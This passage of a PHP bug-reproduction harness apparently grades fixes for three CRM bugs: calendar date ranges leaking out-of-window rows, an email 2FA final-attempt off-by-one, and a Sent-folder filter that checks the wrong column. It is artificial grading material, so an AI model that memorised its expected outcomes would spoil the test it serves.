        public function getCapturedSql(): array
        {
            return $this->capturedSql;
        }

        protected function write(LogRecord $record): void
        {
            if (($record->context['isSql'] ?? false) === true) {
                $sql = $record->message;
                if (str_starts_with($sql, 'SQL: ')) {
                    $sql = substr($sql, 5);
                }
                $this->capturedSql[] = $sql;
            }
        }
    };

    $sqlApp = new Application(new ApplicationParams(noErrorHandler: true, binding: $sqlLoggingBinding));
    /** @var Log $sqlLog */
    $sqlLog = $sqlApp->getContainer()->getByClass(Log::class);
    $sqlLog->pushHandler($sqlCaptureHandler);
    $sqlApp->setupSystemUser();

    // Part A: Execute real UserCalendar, TeamCalendar, and SpecificCalendar getNonWorkingDates()
    // against MariaDB for 2026-05-01..2026-05-05 so fixing only UserCalendar cannot falsely report FIXED.
    $calendarFactory = $sqlApp->getInjectableFactory()->create(CalendarFactory::class);
    $userCalendar = $calendarFactory->createForUser($wtUser);
    $userCalendarForUserRanges = $calendarFactory->createForUser($wtUserForUserRanges);
    $teamCalendar = $calendarFactory->createForTeam($wtTeam);
    $specificCalendar = $calendarFactory->create($calendarEntity);

    if (
        !$userCalendar->isAvailable()
        || !$userCalendarForUserRanges->isAvailable()
        || !$teamCalendar->isAvailable()
    ) {
        throw new RuntimeException('WorkingTime calendar isAvailable() returned false for BUG-02.');
    }

    $windowFromDate = Date::fromString('2026-05-01');
    $windowToDate = Date::fromString('2026-05-05');

    $sqlCaptureHandler->reset();
    $userCalNonWorking = $userCalendar->getNonWorkingDates($windowFromDate, $windowToDate);
    $calendarRunSql = array_values(array_filter(
        $sqlCaptureHandler->getCapturedSql(),
        static fn (string $sql): bool => stripos($sql, 'working_time_range') !== false
    ));

    $sqlCaptureHandler->reset();
    $userRangesNonWorking = $userCalendarForUserRanges->getNonWorkingDates($windowFromDate, $windowToDate);
    $userRangesRunSql = array_values(array_filter(
        $sqlCaptureHandler->getCapturedSql(),
        static fn (string $sql): bool => stripos($sql, 'working_time_range') !== false
    ));

    $sqlCaptureHandler->reset();
    $teamCalNonWorking = $teamCalendar->getNonWorkingDates($windowFromDate, $windowToDate);
    $teamRunSql = array_values(array_filter(
        $sqlCaptureHandler->getCapturedSql(),
        static fn (string $sql): bool => stripos($sql, 'working_time_range') !== false
    ));

    $sqlCaptureHandler->reset();
    $specificCalNonWorking = $specificCalendar->getNonWorkingDates($windowFromDate, $windowToDate);
    $specificRunSql = array_values(array_filter(
        $sqlCaptureHandler->getCapturedSql(),
        static fn (string $sql): bool => stripos($sql, 'working_time_range') !== false
    ));

    $extractSortedDates = static function (array $workingDates): array {
        /** @var WorkingDate[] $workingDates */
        $dates = array_map(
            static fn (WorkingDate $d): string => $d->getDate()->toString(),
            $workingDates
        );
        sort($dates);

        return $dates;
    };

    $userCalDates = $extractSortedDates($userCalNonWorking);
    $userRangesDates = $extractSortedDates($userRangesNonWorking);
    $teamCalDates = $extractSortedDates($teamCalNonWorking);
    $specificCalDates = $extractSortedDates($specificCalNonWorking);

    $fetchRangesSql = '';
    foreach ($calendarRunSql as $sql) {
        if (stripos($sql, 'working_time_calendar') !== false || stripos($sql, 'calendars') !== false) {
            $fetchRangesSql = $sql;
        }
    }

    $fetchUserRangesSql = '';
    foreach ($userRangesRunSql as $sql) {
        if (stripos($sql, 'user_working_time_range') !== false || stripos($sql, 'users') !== false) {
            $fetchUserRangesSql = $sql;
        }
    }

    $teamFetchRangesSql = $teamRunSql[0] ?? '';
    $specificFetchRangesSql = $specificRunSql[0] ?? '';

    // Base Part A REPRODUCED/FIXED verdicts on actually returned date ranges (not a brittle SQL operand-order regex).
    $leakedPast = in_array('2020-01-01', $userCalDates, true);
    $leakedFuture = in_array('2030-06-01', $userCalDates, true);
    $hasInWindowHoliday = in_array('2026-05-04', $userCalDates, true);

    $userLeakedPast = in_array('2019-01-01', $userRangesDates, true);
    $userLeakedFuture = in_array('2031-06-01', $userRangesDates, true);
    $userHasInWindowHoliday = in_array('2026-05-04', $userRangesDates, true);

    $teamLeakedPast = in_array('2020-01-01', $teamCalDates, true);
    $teamLeakedFuture = in_array('2030-06-01', $teamCalDates, true);
    $teamHasInWindowHoliday = in_array('2026-05-04', $teamCalDates, true);

    $specificLeakedPast = in_array('2020-01-01', $specificCalDates, true);
    $specificLeakedFuture = in_array('2030-06-01', $specificCalDates, true);
    $specificHasInWindowHoliday = in_array('2026-05-04', $specificCalDates, true);

    $fetchRangesReproduced = $hasInWindowHoliday && ($leakedPast || $leakedFuture);
    $fetchRangesFixed = $userCalDates === ['2026-05-04'];
    $fetchRangesValid = $fetchRangesReproduced || $fetchRangesFixed;

    $fetchUserRangesReproduced = $userHasInWindowHoliday && ($userLeakedPast || $userLeakedFuture);
    $fetchUserRangesFixed = $userRangesDates === ['2026-05-04'];
    $fetchUserRangesValid = $fetchUserRangesReproduced || $fetchUserRangesFixed;

    $teamFetchRangesReproduced = $teamHasInWindowHoliday && ($teamLeakedPast || $teamLeakedFuture);
    $teamFetchRangesFixed = $teamCalDates === ['2026-05-04'];
    $teamFetchRangesValid = $teamFetchRangesReproduced || $teamFetchRangesFixed;

    $specificFetchRangesReproduced = $specificHasInWindowHoliday && ($specificLeakedPast || $specificLeakedFuture);
    $specificFetchRangesFixed = $specificCalDates === ['2026-05-04'];
    $specificFetchRangesValid = $specificFetchRangesReproduced || $specificFetchRangesFixed;

    $partAValid = $fetchRangesValid
        && $fetchUserRangesValid
        && $teamFetchRangesValid
        && $specificFetchRangesValid;
    $partAFixed = $partAValid
        && $fetchRangesFixed
        && $fetchUserRangesFixed
        && $teamFetchRangesFixed
        && $specificFetchRangesFixed;
    $partAReproduced = $partAValid
        && ($fetchRangesReproduced
            || $fetchUserRangesReproduced
            || $teamFetchRangesReproduced
            || $specificFetchRangesReproduced);

    // Part B: Wrap the real MariaDB WorkingTimeRange table in a Calendar implementation using the
    // CORRECT interval-overlap predicate (`dateEnd >= $from AND dateStart <= $to`) and capture
    // the exact ($fromDate, $toDate) requested by Extractor::extract(), extractInversion(), and extractAllDay().
    $recordingDbCalendar = new class ($em, $calendarEntity) implements Calendar {
        /** @var array<int, array{method: string, from: string, to: string, matchedRanges: int, sql: string}> */
        private array $recordedCalls = [];

        private CalendarUtil $util;
        private DateTimeZone $timezone;

        public function __construct(
            private EntityManager $entityManager,
            private WorkingTimeCalendar $workingTimeCalendar,
        ) {
            $this->util = new CalendarUtil($workingTimeCalendar);
            $this->timezone = $workingTimeCalendar->getTimeZone() ?? new DateTimeZone('UTC');
        }

        /**
         * @return array<int, array{method: string, from: string, to: string, matchedRanges: int, sql: string}>
         */
        public function getRecordedCalls(): array
        {
            return $this->recordedCalls;
        }

        public function resetRecordedCalls(): void
        {
            $this->recordedCalls = [];
        }

        public function getTimezone(): DateTimeZone
        {
            return $this->timezone;
        }

        /**
         * @return WorkingWeekday[]
         */
        public function getWorkingWeekdays(): array
        {
            return $this->workingTimeCalendar->getWorkingWeekdays();
        }

        /**
         * @return WorkingDate[]
         */
        public function getNonWorkingDates(Date $from, Date $to): array
        {
            return $this->queryRealDbByType('getNonWorkingDates', $from, $to, WorkingTimeRange::TYPE_NON_WORKING);
        }

        /**
         * @return WorkingDate[]
         */
        public function getWorkingDates(Date $from, Date $to): array
        {
            return $this->queryRealDbByType('getWorkingDates', $from, $to, WorkingTimeRange::TYPE_WORKING);
        }

        /**
         * @return WorkingDate[]
         */
        private function queryRealDbByType(string $method, Date $from, Date $to, string $type): array
        {
            $query = $this->entityManager
                ->getQueryBuilder()
                ->select()
                ->from(WorkingTimeRange::ENTITY_TYPE)
                ->leftJoin('calendars')
                ->where(
                    Condition::equal(
                        Expression::column('calendars.id'),
                        $this->workingTimeCalendar->getId()
                    )
                )
                ->where(
                    AndGroup::create(
                        Condition::greaterOrEqual(
                            Expression::column('dateEnd'),
                            $from->toString()
                        ),
                        Condition::lessOrEqual(
                            Expression::column('dateStart'),
                            $to->toString()
                        ),
                    )
                )
                ->build();

            $sql = $this->entityManager->getQueryComposer()->compose($query);

            $collection = $this->entityManager
                ->getRDBRepositoryByClass(WorkingTimeRange::class)
                ->clone($query)
                ->find();

            $dates = [];
            $matchedCount = 0;

            foreach ($collection as $range) {
                $matchedCount++;
                if ($range->getType() === $type) {
                    $dates = array_merge($dates, $this->util->rangeToDates($range));
                }
            }

            $this->recordedCalls[] = [
                'method' => $method,
                'from' => $from->toString(),
                'to' => $to->toString(),
                'matchedRanges' => $matchedCount,
                'sql' => $sql,
            ];

            return $dates;
        }
    };

    $extractor = new Extractor();
    $fromDt = DateTime::fromString('2026-05-01 00:00:00');
    $toDt = DateTime::fromString('2026-05-05 23:59:59');

    $extractedRanges = $extractor->extract($recordingDbCalendar, $fromDt, $toDt);
    $callsAfterExtract = $recordingDbCalendar->getRecordedCalls();
    $recordingDbCalendar->resetRecordedCalls();

    $extractedInversionRanges = $extractor->extractInversion($recordingDbCalendar, $fromDt, $toDt);
    $callsAfterExtractInversion = $recordingDbCalendar->getRecordedCalls();
    $recordingDbCalendar->resetRecordedCalls();

    $extractedAllDayRanges = $extractor->extractAllDay($recordingDbCalendar, $fromDt, $toDt);
    $callsAfterExtractAllDay = $recordingDbCalendar->getRecordedCalls();

    // Also run Extractor::extract() against the live UserCalendar to prove how the OrGroup bug masks Extractor's typo.
    $maskedUserCalExtracted = $extractor->extract($userCalendar, $fromDt, $toDt);

    $extractWorkingDays = array_values(array_unique(array_map(
        static fn (array $pair): string => $pair[0]->toDateTime()->format('Y-m-d'),
        $extractedRanges
    )));
    $extractAllDayWorkingDays = array_values(array_unique(array_map(
        static fn (array $pair): string => $pair[0]->toDateTime()->format('Y-m-d'),
        $extractedAllDayRanges
    )));
    $extractInversionSpans = array_map(
        static fn (array $pair): array => [$pair[0]->toString(), $pair[1]->toString()],
        $extractedInversionRanges
    );
    $maskedUserCalWorkingDays = array_values(array_unique(array_map(
        static fn (array $pair): string => $pair[0]->toDateTime()->format('Y-m-d'),
        $maskedUserCalExtracted
    )));

    $extractRequestedTo = $callsAfterExtract[0]['to'] ?? '';
    $extractRequestedFrom = $callsAfterExtract[0]['from'] ?? '';
    $extractAllDayRequestedTo = $callsAfterExtractAllDay[0]['to'] ?? '';
    $extractAllDayRequestedFrom = $callsAfterExtractAllDay[0]['from'] ?? '';

    $extractReproduced = $extractRequestedTo === '2026-05-02'
        && in_array('2026-05-04', $extractWorkingDays, true)
        && count($extractInversionSpans) === 4;
    $extractFixed = in_array($extractRequestedTo, ['2026-05-05', '2026-05-06'], true)
        && $extractWorkingDays === ['2026-05-01', '2026-05-05']
        && count($extractInversionSpans) === 3;
    $extractValid = $extractReproduced || $extractFixed;

    $extractAllDayReproduced = $extractAllDayRequestedTo === '2026-05-02'
        && in_array('2026-05-04', $extractAllDayWorkingDays, true);
    $extractAllDayFixed = in_array($extractAllDayRequestedTo, ['2026-05-05', '2026-05-06'], true)
        && $extractAllDayWorkingDays === ['2026-05-01', '2026-05-05'];
    $extractAllDayValid = $extractAllDayReproduced || $extractAllDayFixed;

    $endToEndUserCalFixed = $maskedUserCalWorkingDays === ['2026-05-01', '2026-05-05'];

    $partBValid = $extractValid && $extractAllDayValid;
    $partBFixed = $partBValid && $extractFixed && $extractAllDayFixed && $endToEndUserCalFixed;
    $partBReproduced = $partBValid && ($extractReproduced || $extractAllDayReproduced);

    if (!$partAValid || !$partBValid) {
        $status = 'ERROR';
    } elseif ($partAFixed && $partBFixed) {
        $status = 'FIXED';
    } elseif ($partAReproduced || $partBReproduced) {
        $status = 'REPRODUCED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_02_ID,
        'status' => $status,
        'expected' => 'Part A: UserCalendar::fetchRanges()/fetchUserRanges(), TeamCalendar::fetchRanges(), and '
            . 'SpecificCalendar::fetchRanges() for 2026-05-01..2026-05-05 must return ONLY [2026-05-04] '
            . '(0 out-of-window rows). Part B: Extractor::extract(), extractInversion(), and extractAllDay() '
            . 'for 2026-05-01..2026-05-05 must query through 2026-05-05 or 2026-05-06 ($to or $to + 1 day) '
            . 'and exclude holiday 2026-05-04 both against the AND-filtered calendar and end-to-end against '
            . 'UserCalendar, yielding working days [2026-05-01, 2026-05-05] (3 inverted non-working spans).',
        'actual' => sprintf(
            'Part A (%s): UserCalendar::fetchRanges=%d dates (leaked2020=%s, leaked2030=%s), '
            . 'UserCalendar::fetchUserRanges=%d dates (leaked2019=%s, leaked2031=%s), '
            . 'TeamCalendar::fetchRanges=%d dates (leaked2020=%s, leaked2030=%s), '
            . 'SpecificCalendar::fetchRanges=%d dates (leaked2020=%s, leaked2030=%s). '
            . 'Part B (%s): Extractor::extract() queried %s..%s (workingDays=[%s], inversionSpans=%d) and '
            . 'extractAllDay() queried %s..%s (workingDays=[%s]); end-to-end UserCalendar workingDays=[%s].',
            $partAReproduced ? 'REPRODUCED' : ($partAFixed ? 'FIXED' : 'UNEXPECTED'),
            count($userCalDates),
            $leakedPast ? 'YES' : 'NO',
            $leakedFuture ? 'YES' : 'NO',
            count($userRangesDates),
            $userLeakedPast ? 'YES' : 'NO',
            $userLeakedFuture ? 'YES' : 'NO',
            count($teamCalDates),
            $teamLeakedPast ? 'YES' : 'NO',
            $teamLeakedFuture ? 'YES' : 'NO',
            count($specificCalDates),
            $specificLeakedPast ? 'YES' : 'NO',
            $specificLeakedFuture ? 'YES' : 'NO',
            $partBReproduced ? 'REPRODUCED' : ($partBFixed ? 'FIXED' : 'UNEXPECTED'),
            $extractRequestedFrom,
            $extractRequestedTo,
            implode(', ', $extractWorkingDays),
            count($extractInversionSpans),
            $extractAllDayRequestedFrom,
            $extractAllDayRequestedTo,
            implode(', ', $extractAllDayWorkingDays),
            implode(', ', $maskedUserCalWorkingDays),
        ),
        'evidence' => [
            'calendarId' => $calendarEntity->getId(),
            'userId' => $wtUser->getId(),
            'teamId' => $wtTeam->getId(),
            'userRangesCalendarId' => $userRangesCalendar->getId(),
            'userRangesUserId' => $wtUserForUserRanges->getId(),
            'createdRangeIds' => $createdRangeIds,
            'createdUserRangeIds' => $createdUserRangeIds,
            'partA_calendarOrGroupScan' => [
                'verdict' => $partAReproduced ? 'REPRODUCED' : ($partAFixed ? 'FIXED' : 'ERROR'),
                'queryWindow' => ['from' => '2026-05-01', 'to' => '2026-05-05'],
                'userCalendarFetchRanges' => [
                    'verdict' => $fetchRangesReproduced ? 'REPRODUCED' : ($fetchRangesFixed ? 'FIXED' : 'ERROR'),
                    'returnedNonWorkingDateCount' => count($userCalDates),
                    'returnedNonWorkingDates' => $userCalDates,
                    'leakedFarPast2020' => $leakedPast,
                    'leakedFarFuture2030' => $leakedFuture,
                    'includedInWindow20260504' => $hasInWindowHoliday,
                    'executedSql' => $fetchRangesSql,
                ],
                'userCalendarFetchUserRanges' => [
                    'verdict' => $fetchUserRangesReproduced ? 'REPRODUCED' : ($fetchUserRangesFixed ? 'FIXED' : 'ERROR'),
                    'returnedNonWorkingDateCount' => count($userRangesDates),
                    'returnedNonWorkingDates' => $userRangesDates,
                    'leakedFarPast2019' => $userLeakedPast,
                    'leakedFarFuture2031' => $userLeakedFuture,
                    'includedInWindow20260504' => $userHasInWindowHoliday,
                    'executedSql' => $fetchUserRangesSql,
                    'allCapturedSql' => $userRangesRunSql,
                ],
                'teamCalendarFetchRanges' => [
                    'verdict' => $teamFetchRangesReproduced ? 'REPRODUCED' : ($teamFetchRangesFixed ? 'FIXED' : 'ERROR'),
                    'returnedNonWorkingDateCount' => count($teamCalDates),
                    'returnedNonWorkingDates' => $teamCalDates,
                    'leakedFarPast2020' => $teamLeakedPast,
                    'leakedFarFuture2030' => $teamLeakedFuture,
                    'includedInWindow20260504' => $teamHasInWindowHoliday,
                    'executedSql' => $teamFetchRangesSql,
                ],
                'specificCalendarFetchRanges' => [
                    'verdict' => $specificFetchRangesReproduced ? 'REPRODUCED' : ($specificFetchRangesFixed ? 'FIXED' : 'ERROR'),
                    'returnedNonWorkingDateCount' => count($specificCalDates),
                    'returnedNonWorkingDates' => $specificCalDates,
                    'leakedFarPast2020' => $specificLeakedPast,
                    'leakedFarFuture2030' => $specificLeakedFuture,
                    'includedInWindow20260504' => $specificHasInWindowHoliday,
                    'executedSql' => $specificFetchRangesSql,
                ],
            ],
            'partB_extractorToDateTypo' => [
                'verdict' => $partBReproduced ? 'REPRODUCED' : ($partBFixed ? 'FIXED' : 'ERROR'),
                'extractWindow' => ['from' => '2026-05-01 00:00:00', 'to' => '2026-05-05 23:59:59'],
                'extractCalendarCalls' => $callsAfterExtract,
                'extractInversionCalendarCalls' => $callsAfterExtractInversion,
                'extractAllDayCalendarCalls' => $callsAfterExtractAllDay,
                'extractWorkingDaysWithProperAndFilter' => $extractWorkingDays,
                'extractInversionSpansWithProperAndFilter' => $extractInversionSpans,
                'extractAllDayWorkingDaysWithProperAndFilter' => $extractAllDayWorkingDays,
                'extractWorkingDaysEndToEndUserCalendar' => $maskedUserCalWorkingDays,
                'endToEndUserCalMatchesExpected' => $endToEndUserCalFixed,
            ],
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-03: Email 2FA Util::verifyCode() rejects the EXACT VALID CODE on the final (5th) attempt.
 *
 * @return array<string, mixed>
 */
function runBug03Email2faFinalAttemptOffByOne(Application $setupApp): array
{
    $sourceFile = BUG_SOURCE_FILES[BUG_03_ID];

    $container = $setupApp->getContainer();

    /** @var EntityManager $em */
    $em = $container->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $container->getByClass(Config::class);

    $maxAttempts = (int) ($config->get('auth2FAEmailCodeAttemptsCount') ?? 5);
    if ($maxAttempts < 2) {
        throw new RuntimeException("auth2FAEmailCodeAttemptsCount must be >= 2, got {$maxAttempts}.");
    }

    $twoFaUser = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug03_2fa_user',
        'firstName' => 'QA',
        'lastName' => 'Bug03TwoFactor',
        User::FIELD_TYPE => User::TYPE_REGULAR,
        User::FIELD_IS_ACTIVE => true,
    ]);

    if (!$twoFaUser instanceof User) {
        throw new RuntimeException('Expected User entity for BUG-03.');
    }

    $util = $setupApp->getInjectableFactory()->create(TwoFactorEmailUtil::class);

    // Control check: verify valid code succeeds when attemptsLeft === 2 (proving code lifetime & matching work).
    $controlCode = '7391542';
    $em->createEntity(TwoFactorCode::ENTITY_TYPE, [
        'code' => $controlCode,
        'userId' => $twoFaUser->getId(),
        'method' => EmailLogin::NAME,
        'attemptsLeft' => 2,
        'isActive' => true,
    ]);
    $controlVerifySucceeded = $util->verifyCode($twoFaUser, $controlCode);

    // Primary test: fresh TwoFactorCode with configured maxAttempts (default 5).
    $validCode = '4829173';
    $wrongCode = '0000000';

    $codeEntity = $em->createEntity(TwoFactorCode::ENTITY_TYPE, [
        'code' => $validCode,
        'userId' => $twoFaUser->getId(),
        'method' => EmailLogin::NAME,
        'attemptsLeft' => $maxAttempts,
        'isActive' => true,
    ]);

    $attemptLog = [];
    $wrongAttemptsCount = $maxAttempts - 1;

    for ($attempt = 1; $attempt <= $wrongAttemptsCount; $attempt++) {
        $ok = $util->verifyCode($twoFaUser, $wrongCode);

        $reloaded = $em->getEntityById(TwoFactorCode::ENTITY_TYPE, $codeEntity->getId());
        if (!$reloaded instanceof TwoFactorCode) {
            throw new RuntimeException('TwoFactorCode disappeared from MariaDB mid-test.');
        }

        $attemptLog[] = [
            'attempt' => $attempt,
            'submitted' => 'WRONG',
            'result' => $ok,
            'attemptsLeftAfter' => $reloaded->getAttemptsLeft(),
            'isActiveAfter' => $reloaded->isActive(),
        ];
    }

    $beforeFinal = $em->getEntityById(TwoFactorCode::ENTITY_TYPE, $codeEntity->getId());
    if (!$beforeFinal instanceof TwoFactorCode) {
        throw new RuntimeException('TwoFactorCode not found before final attempt.');
    }

    $attemptsLeftBeforeFinal = $beforeFinal->getAttemptsLeft();
    $isActiveBeforeFinal = $beforeFinal->isActive();

    // Final allowed attempt (#5): submit the EXACT VALID CODE!
    $finalAttemptResult = $util->verifyCode($twoFaUser, $validCode);

    $afterFinal = $em->getEntityById(TwoFactorCode::ENTITY_TYPE, $codeEntity->getId());
    if (!$afterFinal instanceof TwoFactorCode) {
        throw new RuntimeException('TwoFactorCode not found after final attempt.');
    }

    $attemptsLeftAfterFinal = $afterFinal->getAttemptsLeft();
    $isActiveAfterFinal = $afterFinal->isActive();

    $attemptLog[] = [
        'attempt' => $maxAttempts,
        'submitted' => 'EXACT_VALID_CODE',
        'result' => $finalAttemptResult,
        'attemptsLeftAfter' => $attemptsLeftAfterFinal,
        'isActiveAfter' => $isActiveAfterFinal,
    ];

    $allWrongAttemptsRejected = true;
    for ($i = 0; $i < $wrongAttemptsCount; $i++) {
        if ($attemptLog[$i]['result'] !== false) {
            $allWrongAttemptsRejected = false;
            break;
        }
    }

    $preconditionsMet = $controlVerifySucceeded
        && $allWrongAttemptsRejected
        && $attemptsLeftBeforeFinal === 1
        && $isActiveBeforeFinal === true;

    // Lockout verification check: a 2nd TwoFactorCode (isolated on its own user) with maxAttempts (default 5)
    // must lock out after maxAttempts consecutive WRONG codes (attempts_left=0, is_active=0 in MariaDB),
    // and attempt #(maxAttempts+1) with the EXACT valid code must STILL return false.
    // Prevents deleting the lockout block in Email/Util.php:115-120 from falsely reporting FIXED.
    $lockoutUser = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug03_2fa_lockout_user',
        'firstName' => 'QA',
        'lastName' => 'Bug03TwoFactorLockout',
        User::FIELD_TYPE => User::TYPE_REGULAR,
        User::FIELD_IS_ACTIVE => true,
    ]);

    if (!$lockoutUser instanceof User) {
        throw new RuntimeException('Expected lockout User entity for BUG-03.');
    }

    $lockoutValidCode = '6194825';
    $lockoutWrongCode = '9999999';

    $lockoutCodeEntity = $em->createEntity(TwoFactorCode::ENTITY_TYPE, [
        'code' => $lockoutValidCode,
        'userId' => $lockoutUser->getId(),
        'method' => EmailLogin::NAME,
        'attemptsLeft' => $maxAttempts,
        'isActive' => true,
    ]);

    $lockoutAttemptLog = [];
    $lockoutAllWrongRejected = true;

    for ($attempt = 1; $attempt <= $maxAttempts; $attempt++) {
        $ok = $util->verifyCode($lockoutUser, $lockoutWrongCode);
        if ($ok !== false) {
            $lockoutAllWrongRejected = false;
        }

        $reloadedLockout = $em->getEntityById(TwoFactorCode::ENTITY_TYPE, $lockoutCodeEntity->getId());
        if (!$reloadedLockout instanceof TwoFactorCode) {
            throw new RuntimeException('Lockout TwoFactorCode disappeared from MariaDB mid-test.');
        }

        $lockoutAttemptLog[] = [
            'attempt' => $attempt,
            'submitted' => 'WRONG',
            'result' => $ok,
            'attemptsLeftAfter' => $reloadedLockout->getAttemptsLeft(),
            'isActiveAfter' => $reloadedLockout->isActive(),
        ];
    }

    $lockoutDbAttemptsLeft = (int) $em->getSqlExecutor()
        ->execute("SELECT attempts_left FROM two_factor_code WHERE id = '{$lockoutCodeEntity->getId()}'")
        ->fetchColumn();
    $lockoutDbIsActive = (int) $em->getSqlExecutor()
        ->execute("SELECT is_active FROM two_factor_code WHERE id = '{$lockoutCodeEntity->getId()}'")
        ->fetchColumn();

    $lockoutPostExhaustionResult = $util->verifyCode($lockoutUser, $lockoutValidCode);
    $afterLockoutSixth = $em->getEntityById(TwoFactorCode::ENTITY_TYPE, $lockoutCodeEntity->getId());
    if (!$afterLockoutSixth instanceof TwoFactorCode) {
        throw new RuntimeException('Lockout TwoFactorCode not found after post-exhaustion attempt.');
    }

    $lockoutAttemptLog[] = [
        'attempt' => $maxAttempts + 1,
        'submitted' => 'EXACT_VALID_CODE_AFTER_LOCKOUT',
        'result' => $lockoutPostExhaustionResult,
        'attemptsLeftAfter' => $afterLockoutSixth->getAttemptsLeft(),
        'isActiveAfter' => $afterLockoutSixth->isActive(),
    ];

    $lockoutCheckPassed = $lockoutAllWrongRejected
        && $lockoutDbAttemptsLeft === 0
        && $lockoutDbIsActive === 0
        && $lockoutPostExhaustionResult === false;

    if (
        $preconditionsMet
        && $lockoutCheckPassed
        && $finalAttemptResult === false
        && $attemptsLeftAfterFinal === 0
        && !$isActiveAfterFinal
    ) {
        $status = 'REPRODUCED';
    } elseif ($preconditionsMet && $finalAttemptResult === true && !$isActiveAfterFinal && $lockoutCheckPassed) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_03_ID,
        'status' => $status,
        'expected' => "After {$wrongAttemptsCount} wrong attempts (attemptsLeft=1, isActive=true), "
            . "attempt #{$maxAttempts} submitting the exact valid 2FA code must return true; AND on a "
            . "second code, {$maxAttempts} consecutive wrong attempts must all return false, persist "
            . "attempts_left=0 and is_active=0 in MariaDB, and reject attempt #" . ($maxAttempts + 1)
            . " even with the exact valid code.",
        'actual' => sprintf(
            'Control (attemptsLeft=2, valid code)=%s; after %d wrong attempts attemptsLeft=%d isActive=%s; '
            . 'attempt #%d with EXACT valid code returned %s (attemptsLeftAfter=%d, isActiveAfter=%s); '
            . 'lockout check (%d wrong codes -> allFalse=%s, dbAttemptsLeft=%d, dbIsActive=%d, '
            . 'attempt #%d validCode=%s, passed=%s).',
            $controlVerifySucceeded ? 'true' : 'false',
            $wrongAttemptsCount,
            $attemptsLeftBeforeFinal,
            $isActiveBeforeFinal ? 'true' : 'false',
            $maxAttempts,
            $finalAttemptResult ? 'true' : 'false',
            $attemptsLeftAfterFinal,
            $isActiveAfterFinal ? 'true' : 'false',
            $maxAttempts,
            $lockoutAllWrongRejected ? 'true' : 'false',
            $lockoutDbAttemptsLeft,
            $lockoutDbIsActive,
            $maxAttempts + 1,
            $lockoutPostExhaustionResult ? 'true' : 'false',
            $lockoutCheckPassed ? 'PASS' : 'FAIL',
        ),
        'evidence' => [
            'userId' => $twoFaUser->getId(),
            'twoFactorCodeId' => $codeEntity->getId(),
            'configuredMaxAttempts' => $maxAttempts,
            'controlValidCodeAtAttemptsLeft2' => $controlVerifySucceeded,
            'attemptsLeftBeforeFinal' => $attemptsLeftBeforeFinal,
            'isActiveBeforeFinal' => $isActiveBeforeFinal,
            'finalAttemptResult' => $finalAttemptResult,
            'attemptsLeftAfterFinal' => $attemptsLeftAfterFinal,
            'isActiveAfterFinal' => $isActiveAfterFinal,
            'attemptLog' => $attemptLog,
            'lockoutCheck' => [
                'userId' => $lockoutUser->getId(),
                'twoFactorCodeId' => $lockoutCodeEntity->getId(),
                'allWrongAttemptsRejected' => $lockoutAllWrongRejected,
                'dbAttemptsLeftAfterWrong' => $lockoutDbAttemptsLeft,
                'dbIsActiveAfterWrong' => $lockoutDbIsActive,
                'postExhaustionValidCodeResult' => $lockoutPostExhaustionResult,
                'passed' => $lockoutCheckPassed,
                'attemptLog' => $lockoutAttemptLog,
            ],
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-04: Email InFolder::convertSent() checks `groupFolderId != 'Trash'` instead of
 * `groupStatusFolder != 'Trash'`, leaking group-trashed Sent emails into the `sent` folder.
 *
 * @return array<string, mixed>
 */
function runBug04EmailSentFolderGroupTrashColumn(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_04_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $userName = 'repro_bug04_email_user';
    $userPassword = 'Bug04UserPass123!';

    $emailUser = reproCreateRegularUserWithRole($setupApp, $userName, $userPassword, [
        Email::ENTITY_TYPE => [
            'create' => 'yes',
            'read' => 'all',
            'edit' => 'all',
            'delete' => 'all',
        ],
    ]);

    // Create a real GroupEmailFolder (so groupFolderId is non-null and != 'Trash').
    $groupFolder = $em->createEntity(GroupEmailFolder::ENTITY_TYPE, [
        'name' => 'BUG04 Group Email Folder',
    ]);

    // Email 1 (target): Sent email in the group folder moved to GROUP TRASH (groupStatusFolder='Trash'),
    // while the user's personal email_user.inTrash is false.
    $trashedGroupSentEmail = $em->createEntity(
        Email::ENTITY_TYPE,
        [
            'name' => 'BUG04 Group-Trashed Sent Email',
            Email::FIELD_STATUS => Email::STATUS_SENT,
            'dateSent' => '2026-05-01 12:00:00',
            'groupFolderId' => $groupFolder->getId(),
            'groupStatusFolder' => Email::GROUP_STATUS_FOLDER_TRASH,
        ],
        [
            SaveOption::CREATED_BY_ID => $emailUser->getId(),
        ]
    );

    $em->getRelation($trashedGroupSentEmail, 'users')->relate($emailUser, [
        Email::USERS_COLUMN_IN_TRASH => false,
        Email::USERS_COLUMN_IN_ARCHIVE => false,
        Email::USERS_COLUMN_IS_READ => true,
    ]);

    // Email 2 (positive control A): normal non-trashed Sent email (no group folder).
    $activeSentEmail = $em->createEntity(
        Email::ENTITY_TYPE,
        [
            'name' => 'BUG04 Active Sent Email Control',
            Email::FIELD_STATUS => Email::STATUS_SENT,
            'dateSent' => '2026-05-01 12:05:00',
            'groupFolderId' => null,
            'groupStatusFolder' => null,
        ],
        [
            SaveOption::CREATED_BY_ID => $emailUser->getId(),
        ]
    );

    $em->getRelation($activeSentEmail, 'users')->relate($emailUser, [
        Email::USERS_COLUMN_IN_TRASH => false,
        Email::USERS_COLUMN_IN_ARCHIVE => false,
        Email::USERS_COLUMN_IS_READ => true,
    ]);

    // Email 3 (positive control B): non-trashed Sent email INSIDE the GroupEmailFolder with
    // groupStatusFolder = null. Guards against a naive fix (`groupStatusFolder != 'Trash'` without
    // handling SQL NULL three-valued logic) accidentally hiding legitimate group-folder Sent mail.
    $activeGroupSentEmail = $em->createEntity(
        Email::ENTITY_TYPE,
        [
            'name' => 'BUG04 Active Group Sent Email Control',
            Email::FIELD_STATUS => Email::STATUS_SENT,
            'dateSent' => '2026-05-01 12:06:00',
            'groupFolderId' => $groupFolder->getId(),
            'groupStatusFolder' => null,
        ],
        [
